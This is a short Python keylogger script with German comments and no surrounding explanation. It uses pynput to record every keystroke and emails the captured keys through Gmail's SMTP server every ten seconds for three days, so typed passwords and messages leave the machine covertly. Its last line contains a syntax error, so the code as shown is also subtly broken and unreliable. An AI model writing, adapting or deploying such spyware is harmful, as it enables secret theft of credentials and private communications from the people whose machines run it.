from pynput import keyboard
import smtplib, ssl, time

GMAIL = ""        # deine Email
PASSWORD = ""     # dein Passwort
DELAY = 10        # Zeit zwischen Emails
STOP_AFTER = 3 * 24 * 60 * 60  # 3 Tage in Sekunden

keys = []
start_time = time.time()

def send_keys():
    if keys:
        msg = " ".join(keys)
        keys.clear()
        context = ssl.create_default_context()
        with smtplib.SMTP_SSL("smtp.gmail.com", 465, context=context) as s:
            s.login(GMAIL, PASSWORD)
            s.sendmail(GMAIL, GMAIL, msg)

def on_press(key):
    keys.append(str(key))

listener = keyboard.Listener(on_press=on_press)
listener.start()

try:
    while time.time() - start_time < STOP_AFTER:
        time.sleep(DELAY)
        send_keys()
except KeyboardInterrupt:
    send_keys():
